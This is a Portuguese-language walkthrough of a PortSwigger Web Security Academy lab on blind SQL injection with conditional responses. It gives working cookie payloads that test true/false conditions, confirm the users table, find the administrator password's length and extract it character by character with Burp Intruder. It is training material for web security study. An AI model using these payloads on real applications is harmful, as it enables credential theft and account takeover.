# Lab 11 — Blind SQL injection with conditional responses

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses
**Categoria:** SQL Injection

## Objetivo
Explorar uma vulnerabilidade de blind SQL injection no cookie `TrackingId` para descobrir a senha do usuário `administrator` e fazer login, usando como oráculo o texto "Welcome back" que aparece quando a query retorna resultados.

## Vulnerabilidade
A aplicação executa `SELECT TrackingId FROM TrackedUsers WHERE TrackingId = '<cookie_value>'`. Se a query retornar resultados, exibe "Welcome back" na página. Se não retornar, a mensagem não aparece. Essa diferença de resposta permite inferir verdadeiro/falso sobre dados do banco — uma técnica de blind SQL injection com respostas condicionais.

## Passos para resolver
1. Confirmar a vulnerabilidade:
   - `TrackingId=xyz' AND '1'='1` → "Welcome back" aparece (condição verdadeira)
   - `TrackingId=xyz' AND '1'='2` → "Welcome back" NÃO aparece (condição falsa)

2. Confirmar que a tabela `users` existe:
   ```
   TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
   ```
   "Welcome back" aparece = tabela existe.

3. Confirmar que o usuário `administrator` existe:
   ```
   TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
   ```

4. Determinar o comprimento da senha (testar progressivamente):
   ```
   TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>19)='a
   ```
   Quando `>19` retorna "Welcome back" e `>20` não retorna, a senha tem 20 caracteres.

5. Extrair cada caractere da senha via Burp Intruder (Cluster bomb):
   - Payload set 1: índice do caractere (1 a 20)
   - Payload set 2: caracteres a-z, 0-9
   - Grep — Match: `Welcome back`
   - Cada resultado com "Welcome back" revela o caractere na posição correspondente.

6. Montar a senha completa e fazer login em `/login` como `administrator`.

## Payload
Teste de comprimento:
```
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
```

Extração de caractere (Burp Intruder — Cluster bomb):
```
TrackingId=xyz' AND (SELECT SUBSTRING(password,§1§,1) FROM users WHERE username='administrator')='§a§
```

Configuração do Burp Intruder:
- Tipo de ataque: Cluster bomb
- Payload set 1: números de 1 a 20 (posição do caractere)
- Payload set 2: caracteres `a-z` e `0-9`
- Grep — Match: `Welcome back`

## Por que funciona
- Esta técnica extrai informações binariamente: a cada teste, sabemos se um caractere específico corresponde ao valor real.
- `SUBSTRING(string, posição, comprimento)` extrai um caractere por vez da senha — em PostgreSQL/MySQL o índice começa em 1.
- Com 20 caracteres e ~36 possibilidades por posição, são necessárias no máximo 720 requisições (20 × 36).
- O Intruder do Burp Community Edition é lento (thread única); o Burp Professional ou o Turbo Intruder são mais eficientes.
- A presença ou ausência do texto "Welcome back" é o oráculo que permite inferir o valor de cada caractere sem que a query retorne dados diretamente.
